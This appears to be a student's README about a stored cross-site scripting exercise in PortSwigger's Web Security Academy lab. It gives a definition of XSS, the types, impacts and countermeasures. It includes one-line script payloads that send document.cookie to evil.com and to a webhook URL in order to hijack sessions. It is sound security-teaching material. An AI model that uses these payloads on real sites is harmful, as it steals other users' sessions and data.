# Application-security-XSS
Write a Python script that demonstrates a simple cross-site scripting (XSS) attack. 

🔐 **Demonstrating Stored Cross-Site Scripting (XSS) Attack**
As part of my web application security learning, I completed a hands-on *Stored XSS* lab using [PortSwigger Web Security Academy](https://portswigger.net/web-security).

✅ **Objective**
To understand and demonstrate how a *stored cross-site scripting (XSS)* vulnerability works in a controlled, legal environment.

🛠 **Steps Followed**
1. *Signed up* on [PortSwigger Web Security Academy](https://portswigger.net/web-security)
2. Accessed the lab titled:
   > *"Stored XSS into HTML context with nothing encoded"*
3. Navigated to a post with a comment section (frog image)
4. Submitted this XSS payload as a comment:
   html
   <script>alert('xss')</script>
5. Upon reloading the page, the JavaScript executed — confirming the XSS vulnerability.
   
🔍 **Key Takeaway**
This lab demonstrates how an attacker can store malicious scripts on a website, affecting every user who views that content.

🔐 **Mitigation Measures**
- Input validation and output encoding
- Use of secure frameworks
- Implementing a strong Content Security Policy (CSP)
  
📂**Documentation**
     The full demo and notes are included in this repository.  


**Provide a brief explanation of what cross-site scripting is and how it can be exploited.** 

 **What is Cross-Site Scripting (XSS)**?
Cross-Site Scripting (XSS) is a type of web security vulnerability that allows attackers to inject malicious scripts (usually JavaScript) into webpages viewed by other users.

⚙ **How XSS Works**:
When a website fails to properly validate or encode user input, attackers can inject scripts that:
- Run in other users’ browsers
- Steal cookies, session tokens, or sensitive data
- Deface websites or redirect users to malicious pages

🧨 **Example Exploit**:
A user posts this in a comment box:
html
*<script>fetch('http://evil.com/steal?cookie=' + document.cookie)</script>*
If the site doesn’t sanitize input, any user who loads that page triggers the script — exposing their session data to the attacker.

🧰 **Types of XSS**:
1. Stored XSS: Script is permanently stored on the server (e.g., in a comment)
2. Reflected XSS: Script is in a URL and reflected in the response
3. DOM-Based XSS: Script manipulates the DOM on the client side

✅ **Preventive Measures**:
- Sanitize and validate user input
- Encode output for HTML, JS, URLs, etc.
- Implement Content Security Policy (CSP)
- Use frameworks with built-in XSS protection (e.g., React, Django)




**Execute the script against a vulnerable web application (you can create a basic web
application for this purpose) and demonstrate the impact of the XSS attack.**

🔐 **Cross-Site Scripting (XSS) Demonstration**

🎯 Objective
To demonstrate a stored XSS attack that captures session cookies from a vulnerable web application.

🧪 Steps Performed
1. Selected Vulnerable Lab:  
   - Used PortSwigger Web Security Academy's Stored XSS lab.

2. Prepared Webhook Listener:  
   - Created a webhook using [Webhook.site](https://webhook.site) to capture exfiltrated data.

3. Injected Malicious Script:
    html
   <script>
     fetch("https://your-webhook-url.com/?cookie=" + document.cookie)
   </script>
   

4. Execution:  
   - Posted the script as a comment on the vulnerable site.
   - When another user loaded the page, the script executed and sent their cookies to your webhook.

5. Verified the Attack:  
   - Session data appeared on the webhook log.
   - Demonstrated how attackers can hijack sessions.

⚠ Impact of XSS
- Data theft: Session hijacking via stolen cookies  
- User Impersonation: Attackers can act as logged-in users  
- Trust Abuse: Victims think content comes from a trusted site
  

**Explain the countermeasures that can be implemented to mitigate XSS vulnerabilities**. 

🔒**prevention & Countermeasures**

To prevent XSS attacks, web applications should implement the following:
- ✅ Input Sanitization: Clean user input using htmlspecialchars() or similar methods.
- ✅ Content Security Policy (CSP): Restrict the execution of scripts from unknown sources.
- ✅ HttpOnly Cookies: Prevent JavaScript access to sensitive cookies.
- ✅ Secure Flag on Cookies: Ensure cookies are only sent over HTTPS.
- ✅ Escape Dynamic Output: Especially when rendering user-generated content.
- ✅ Use Security Libraries & Frameworks: That auto-handle escaping and validation.
- ✅ Web Application Firewalls (WAF): To detect and block common attack patterns.

  NOTE: kindly find attached screenshots and data of all sites demonstrating the executions. 


